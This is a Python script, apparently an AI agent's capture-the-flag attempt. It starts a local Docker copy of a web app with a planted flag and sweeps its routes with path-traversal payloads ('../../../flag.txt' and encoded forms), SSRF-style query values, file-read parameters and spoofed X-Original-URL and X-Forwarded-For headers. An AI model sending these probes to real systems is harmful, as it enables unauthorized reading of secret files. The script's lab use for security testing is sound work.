#!/usr/bin/env python3
from __future__ import annotations

import contextlib
import http.cookiejar
import json
import os
import shutil
import socket
import sqlite3
import subprocess
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path


CHAL = Path(__file__).resolve().parents[2]
ATTEMPT = Path(__file__).resolve().parent
OUT = ATTEMPT / "unauth_route_corpus_probe"
RUNTIME = OUT / "runtime"
SRC_RUNTIME = CHAL / "solve" / "attempt-codex-03" / "docker_runtime_samples" / "run-0"
IMAGE = os.environ.get("WHCMS_IMAGE", "whcms-codex03-init:latest")
NAME = "whcms-codex09-route-corpus"


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def docker_env() -> dict[str, str]:
    env = os.environ.copy()
    env.setdefault("DOCKER_HOST", f"unix://{Path.home()}/.colima/default/docker.sock")
    return env


def run(cmd: list[str], timeout: int = 60) -> subprocess.CompletedProcess[str]:
    return subprocess.run(cmd, text=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, env=docker_env(), timeout=timeout)


def rel(path: Path) -> str:
    return str(path.relative_to(CHAL))


def free_port() -> int:
    with contextlib.closing(socket.socket(socket.AF_INET, socket.SOCK_STREAM)) as sock:
        sock.bind(("127.0.0.1", 0))
        return int(sock.getsockname()[1])


def prepare() -> None:
    if OUT.exists():
        shutil.rmtree(OUT)
    for sub in ["data", "config", "logs", "uploads", "run"]:
        (RUNTIME / sub).mkdir(parents=True, exist_ok=True)
    for source_rel in [
        "data/whcms.sqlite",
        "config/uov_meta.json",
        "config/uov_public.bin",
        "logs/uov-selftest.log",
        "run/uov_private.json",
        "run/signer_secret",
    ]:
        dst = RUNTIME / source_rel
        dst.parent.mkdir(parents=True, exist_ok=True)
        shutil.copy2(SRC_RUNTIME / source_rel, dst)
    # Keep the DB genuine apart from inserting one visible nonce post so /post/:id controls are stable.
    db = sqlite3.connect(RUNTIME / "data" / "whcms.sqlite")
    try:
        db.execute(
            "insert into posts(title, body, author, public, created_at) values(?,?,?,?,datetime('now'))",
            ("route-corpus-control", "route-corpus-body", "codex09", 1),
        )
        db.commit()
    finally:
        db.close()


def start_stack(port: int) -> subprocess.Popen:
    script = f"""
set -euo pipefail
printf '%s\\n' 'NHNC{{ROUTE_CORPUS_LOCAL_FLAG}}' >/flag.txt
chown root:root /flag.txt
chmod 0400 /flag.txt
export APP_ROOT=/app
export DATA_DIR=/app/data
export CONFIG_DIR=/app/config
export LOG_DIR=/app/logs
export UPLOAD_DIR=/app/uploads
export DB_PATH=/app/data/whcms.sqlite
export PUBLIC_KEY_PATH=/app/config/uov_public.bin
export PRIVATE_KEY_PATH=/run/whcms/uov_private.json
export SIGNER_SECRET_PATH=/run/whcms/signer_secret
export SIGNER_URL=http://127.0.0.1:9100
export HTTP_PORT=3000
export SIGNER_PORT=9100
export WS_SOCKET_PATH=/run/whcms/whws.sock
mkdir -p /app/data /app/config /app/logs /app/uploads /run/whcms
chown -R whcms:whcms /app/data /app/config /app/logs /app/uploads /run/whcms
gosu whcms /app/bin/whcms-signer >/work/{rel(OUT / 'signer.stdout')} 2>/work/{rel(OUT / 'signer.stderr')} &
gosu whcms /app/bin/whws >/work/{rel(OUT / 'whws.stdout')} 2>/work/{rel(OUT / 'whws.stderr')} &
gosu whcms /app/bin/whcms-web >/work/{rel(OUT / 'web.stdout')} 2>/work/{rel(OUT / 'web.stderr')} &
wait
"""
    cmd = [
        "docker",
        "run",
        "--rm",
        "--name",
        NAME,
        "-p",
        f"127.0.0.1:{port}:3000",
        "-v",
        f"{CHAL}:/work",
        "-v",
        f"{RUNTIME / 'data'}:/app/data",
        "-v",
        f"{RUNTIME / 'config'}:/app/config",
        "-v",
        f"{RUNTIME / 'logs'}:/app/logs",
        "-v",
        f"{RUNTIME / 'uploads'}:/app/uploads",
        "-v",
        f"{RUNTIME / 'run'}:/run/whcms",
        "--platform",
        "linux/amd64",
        "--entrypoint",
        "/bin/bash",
        IMAGE,
        "-lc",
        script,
    ]
    return subprocess.Popen(cmd, stdout=(OUT / "docker.stdout").open("wb"), stderr=(OUT / "docker.stderr").open("wb"), env=docker_env())


def request(opener, url: str, method: str = "GET", body: str | None = None, headers: dict | None = None) -> dict:
    data = body.encode() if body is not None else None
    req = urllib.request.Request(url, data=data, headers=headers or {}, method=method)
    try:
        resp = opener.open(req, timeout=5)
    except urllib.error.HTTPError as err:
        resp = err
    except Exception as exc:
        return {"error": repr(exc)}
    raw = resp.read()
    return {
        "status": getattr(resp, "code", None),
        "headers": dict(resp.headers),
        "body_len": len(raw),
        "body_sample": raw[:600].decode("utf-8", "replace"),
    }


def wait_ready(proc: subprocess.Popen, port: int) -> None:
    opener = urllib.request.build_opener(NoRedirect)
    deadline = time.time() + 70
    last = None
    while time.time() < deadline:
        if proc.poll() is not None:
            raise RuntimeError(f"container exited before HTTP was ready rc={proc.returncode}")
        try:
            res = request(opener, f"http://127.0.0.1:{port}/")
            if res.get("status") == 200:
                return
            last = res
        except Exception as exc:
            last = repr(exc)
        time.sleep(0.25)
    raise RuntimeError(f"not ready: {last}")


def candidate_paths() -> list[str]:
    nouns = [
        "admin",
        "admin-note.txt",
        "api",
        "assets",
        "backup",
        "config",
        "config.json",
        "console",
        "data",
        "debug",
        "debug/routes",
        "env",
        "files",
        "flag",
        "flag.txt",
        "health",
        "internal",
        "logs",
        "media",
        "metrics",
        "private",
        "process",
        "public",
        "readflag",
        "routes",
        "server-status",
        "sign-token",
        "source",
        "src",
        "status",
        "static",
        "upload",
        "uploads",
        "version",
        "ws",
    ]
    paths = {
        "/",
        "/login",
        "/logout",
        "/dashboard",
        "/public-key",
        "/post/1",
        "/post/2",
        "/post/3",
    }
    for n in nouns:
        paths.add("/" + n)
        paths.add("/" + n + "/")
        paths.add("/api/" + n)
        paths.add("/internal/" + n)
    files = [
        "admin-note.txt",
        "package.json",
        "server.js",
        "src/server.js",
        "src/config.js",
        "src/auth.js",
        "src/db.js",
        ".env",
        "../data/admin-note.txt",
        "../../data/admin-note.txt",
        "../../../flag.txt",
        "..%2fdata%2fadmin-note.txt",
        "..%2f..%2f..%2fflag.txt",
        "%2e%2e%2fdata%2fadmin-note.txt",
        "%2e%2e/%2e%2e/%2e%2e/flag.txt",
    ]
    for prefix in ["", "/assets", "/public", "/static", "/uploads", "/files", "/data"]:
        for f in files:
            paths.add(prefix + "/" + f if prefix else "/" + f)
    queries = [
        "?file=/flag.txt",
        "?path=/flag.txt",
        "?name=/flag.txt",
        "?url=http://127.0.0.1:9100/sign-token",
        "?next=/flag.txt",
        "?redirect=/flag.txt",
        "?debug=1",
    ]
    base_for_queries = ["/", "/login", "/public-key", "/debug", "/api/debug", "/assets/style.css"]
    for base in base_for_queries:
        for q in queries:
            paths.add(base + q)
    return sorted(paths)


def generic_404(row: dict, path: str, method: str) -> bool:
    body = row.get("body_sample", "")
    status = row.get("status")
    return status == 404 and body.startswith(f"Cannot {method} {path.split('?', 1)[0]}")


def interesting(row: dict, path: str, method: str) -> bool:
    if "error" in row:
        return False
    body = row.get("body_sample", "")
    status = row.get("status")
    loc = row.get("headers", {}).get("Location", "")
    if "NHNC{" in body or "ROUTE_CORPUS_LOCAL_FLAG" in body:
        return True
    if generic_404(row, path, method):
        return False
    if status in {200, 201, 202, 204, 206, 301, 302, 307, 308, 401, 403, 405, 500}:
        if status == 302 and loc == "/login":
            return path not in {"/dashboard", "/upload"}
        return True
    return False


def main() -> int:
    prepare()
    port = free_port()
    proc = start_stack(port)
    base = f"http://127.0.0.1:{port}"
    opener = urllib.request.build_opener(NoRedirect, urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
    methods = ["GET", "HEAD", "POST", "OPTIONS"]
    post_body = json.dumps({"file": "/flag.txt", "path": "/flag.txt", "debug": True})
    try:
        wait_ready(proc, port)
        paths = candidate_paths()
        (OUT / "candidate_paths.txt").write_text("\n".join(paths) + "\n")
        rows = []
        for path in paths:
            for method in methods:
                headers = {
                    "User-Agent": "codex09-route-corpus",
                    "X-Forwarded-For": "127.0.0.1",
                    "X-Original-URL": "/flag.txt",
                    "X-Rewrite-URL": "/flag.txt",
                }
                body = post_body if method == "POST" else None
                if method == "POST":
                    headers["Content-Type"] = "application/json"
                row = request(opener, base + path, method=method, body=body, headers=headers)
                rows.append(
                    {
                        "method": method,
                        "path": path,
                        "status": row.get("status", row.get("error")),
                        "location": row.get("headers", {}).get("Location"),
                        "content_type": row.get("headers", {}).get("Content-Type"),
                        "body_len": row.get("body_len"),
                        "body_sample": row.get("body_sample", ""),
                        "interesting": interesting(row, path, method),
                    }
                )
        hits = [r for r in rows if r["interesting"]]
        flag_hits = [r for r in rows if "NHNC{" in r.get("body_sample", "") or "ROUTE_CORPUS_LOCAL_FLAG" in r.get("body_sample", "")]
        summary = {
            "port": port,
            "path_count": len(paths),
            "request_count": len(rows),
            "interesting_count": len(hits),
            "flag_hit_count": len(flag_hits),
            "hits": hits[:120],
            "flag_hits": flag_hits,
            "status_histogram": {},
        }
        for r in rows:
            key = str(r["status"])
            summary["status_histogram"][key] = summary["status_histogram"].get(key, 0) + 1
        (OUT / "report.json").write_text(json.dumps({"summary": summary, "rows": rows}, indent=2) + "\n")
        (OUT / "summary.json").write_text(json.dumps(summary, indent=2) + "\n")
        print(json.dumps(summary, indent=2))
    finally:
        run(["docker", "rm", "-f", NAME], timeout=20)
        try:
            proc.wait(timeout=10)
        except subprocess.TimeoutExpired:
            proc.kill()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
